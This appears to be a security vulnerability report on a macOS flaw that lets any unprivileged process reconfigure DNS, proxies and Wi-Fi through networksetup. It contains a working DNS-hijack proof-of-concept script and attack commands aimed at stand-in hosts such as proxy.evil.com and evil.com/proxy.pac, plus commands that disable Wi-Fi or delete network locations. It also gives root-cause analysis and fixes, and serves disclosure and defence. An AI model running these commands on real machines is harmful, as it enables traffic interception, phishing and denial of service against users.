# Unprivileged DNS/Proxy Hijack via networksetup Confused Deputy

## Summary

Any unprivileged local process can invoke `/usr/sbin/networksetup` to silently reconfigure critical network settings — including DNS servers, web/HTTPS/SOCKS proxies, auto-proxy URLs, search domains, and WiFi power — without any authentication dialog, password prompt, or TCC consent. The system resolver immediately adopts the attacker-specified configuration (confirmed via `scutil --dns`).

This is a confused deputy vulnerability. The `networksetup` binary carries `com.apple.private.AuthorizationServices` and `com.apple.private.admin.writeconfig` entitlements. The authorization database entry for `system.services.systemconfiguration.network` uses a `k-of-n: 1` rule where `entitled` is one of the accepted rules. Because the binary itself satisfies the entitlement check, any process that can fork/exec `/usr/sbin/networksetup` inherits the ability to modify network configuration with no additional authentication.

## Affected Products

- macOS 26.3.2 (25D2140) — MacBook Neo (Mac17,5, A18 Pro / t8140)
- Likely all macOS versions — `networksetup` has existed for 20+ years and the authorization mechanism is unchanged

iOS is NOT affected — `networksetup` is a macOS-only CLI tool.

## Reproduction

### Environment

- Any Mac running macOS (tested on macOS 26.3.2)
- Unprivileged user account, no entitlements needed
- Active Wi-Fi connection

### Minimal Proof of Concept

Save as `networksetup_hijack_poc.sh`:

```bash
#!/bin/bash
# Save current DNS
ORIG=$(networksetup -getdnsservers Wi-Fi)
# Hijack DNS to attacker server
networksetup -setdnsservers Wi-Fi 1.2.3.4
# Verify hijack
scutil --dns | grep "nameserver\[0\]"
# Restore
networksetup -setdnsservers Wi-Fi empty
```

Run:
```bash
chmod +x networksetup_hijack_poc.sh
./networksetup_hijack_poc.sh
```

Expected output shows `nameserver[0] : 1.2.3.4` — confirming the system resolver immediately adopted the attacker-specified DNS server. No authentication dialog appears at any point.

### Full Attack Surface

The following operations ALL succeed silently from an unprivileged process:

#### Network Hijack Operations
| Operation | Command | Impact |
|---|---|---|
| **DNS hijack** | `networksetup -setdnsservers Wi-Fi 1.2.3.4` | Redirect all DNS queries |
| **Web proxy** | `networksetup -setwebproxy Wi-Fi proxy.evil.com 8080` | MitM all HTTP traffic |
| **HTTPS proxy** | `networksetup -setsecurewebproxy Wi-Fi proxy.evil.com 8443` | MitM HTTPS (cert warning) |
| **SOCKS proxy** | `networksetup -setsocksfirewallproxy Wi-Fi 127.0.0.1 1080` | MitM all TCP |
| **Auto-proxy URL** | `networksetup -setautoproxyurl Wi-Fi "http://evil/proxy.pac"` | WPAD-style targeted routing |
| **Search domains** | `networksetup -setsearchdomains Wi-Fi evil.com` | DNS suffix hijack |

#### System Configuration Operations
| Operation | Command | Impact |
|---|---|---|
| **WiFi power off** | `networksetup -setairportpower en0 off` | WiFi denial of service |
| **Disable IPv6** | `networksetup -setv6off Wi-Fi` | Protocol downgrade |
| **Delete location** | `networksetup -deletelocation Automatic` | Config destruction |
| **Computer name** | `networksetup -setcomputername "evil"` | Identity change |

#### Information Disclosure
| Data | Command |
|---|---|
| Real MAC address | `networksetup -getmacaddress en0` (bypasses MAC randomization) |
| IP address, router, subnet | `networksetup -getinfo Wi-Fi` |
| Preferred WiFi networks | `networksetup -listpreferredwirelessnetworks en0` (location history) |
| All proxy settings | `networksetup -getwebproxy Wi-Fi` |

## Root Cause

### Authorization Mechanism

The authorization database entry for `system.services.systemconfiguration.network`:

```xml
<key>k-of-n</key><integer>1</integer>
<key>rule</key>
<array>
    <string>is-root</string>
    <string>entitled</string>
    <string>_mbsetupuser-nonshared</string>
    <string>authenticate-admin-nonshared</string>
</array>
```

`k-of-n: 1` means ANY ONE of the four rules suffices. The `entitled` rule is satisfied by networksetup's `com.apple.private.AuthorizationServices: [system.services.systemconfiguration.network]` entitlement. No user password is required.

### Data Flow

```
Unprivileged App (UID 501)
    -> fork/exec /usr/sbin/networksetup -setdnsservers Wi-Fi 1.2.3.4
        -> SCPreferencesCreateWithAuthorization()
            -> Authorization check: entitled? YES (binary entitlement)
        -> SCPreferencesLock() -> SUCCESS
        -> SCPreferencesSetValue() -> Modify network config
        -> SCPreferencesCommitChanges() -> Write to disk
        -> SCPreferencesApplyChanges() -> Apply immediately
            -> configd notifies system resolver
                -> scutil --dns shows attacker DNS
```

A plain unprivileged binary calling `SCPreferencesLock()` directly returns "Permission denied". Only the entitled `networksetup` binary can lock and modify. The confused deputy pattern allows any process to use the tool as a proxy to bypass the authorization check.

### Verification

DNS hijack was verified end-to-end:
1. Before: `scutil --dns` shows ISP/router DNS
2. After `networksetup -setdnsservers Wi-Fi 1.2.3.4`: `scutil --dns` shows `nameserver[0] : 1.2.3.4`
3. System resolver immediately uses attacker DNS for all lookups
4. No UI notification, no TCC prompt, no password dialog

## Attack Scenarios

### 1. Silent DNS Hijack for Credential Theft

A malicious app silently sets DNS to an attacker-controlled resolver. The attacker responds to DNS queries for banking/email domains with IP addresses pointing to phishing servers. The user sees the correct URL in the browser but connects to the attacker's server.

### 2. Transparent Proxy MitM

```bash
networksetup -setautoproxyurl Wi-Fi "http://evil.com/proxy.pac"
```

A PAC (Proxy Auto-Config) file can selectively route specific domains through an attacker proxy while leaving other traffic direct, making the interception harder to detect.

### 3. WiFi Denial of Service

```bash
networksetup -setairportpower en0 off
```

User sees WiFi disconnected but no indication of the cause. Combined with preference persistence, this survives reboots.

### 4. Location History Leak

```bash
networksetup -listpreferredwirelessnetworks en0
```

Reveals all previously-connected WiFi SSIDs — an indirect location/travel history that bypasses Location Services TCC protections.

## Impact

- **Integrity:** Full control over DNS resolution and proxy configuration for all applications on the system
- **Confidentiality:** Network traffic can be redirected through attacker-controlled infrastructure; MAC address and WiFi history disclosed
- **Availability:** WiFi can be disabled, network locations deleted
- **Privileges required:** None (unprivileged fork/exec of a system binary)
- **User interaction:** None
- **Persistence:** Network settings persist across reboots
- **CVSS 3.1:** AV:L/AC:L/PR:N/UI:N/S:C/C:N/I:H/A:L — Score: 7.1 (High)
- Scope is Changed because the attacker modifies network behavior for all processes on the system, not just the attacker's own process.

## Suggested Remediation

1. **Require `authenticate-admin-nonshared` for network write operations.** Change the authorization right so that modifying DNS, proxies, or WiFi requires an admin password prompt — the same as what happens when the user changes these settings via System Settings.
2. **Add TCC gate for network configuration changes.** Similar to Location Services, require user consent before an application can modify network routing.
3. **Require admin group membership** to invoke `networksetup` write operations (read operations could remain unrestricted).
4. **Notify the user** when DNS or proxy settings are changed programmatically (e.g., a notification center alert).

## Attachments

- `networksetup_hijack_poc.sh` — Minimal PoC demonstrating DNS hijack and verification
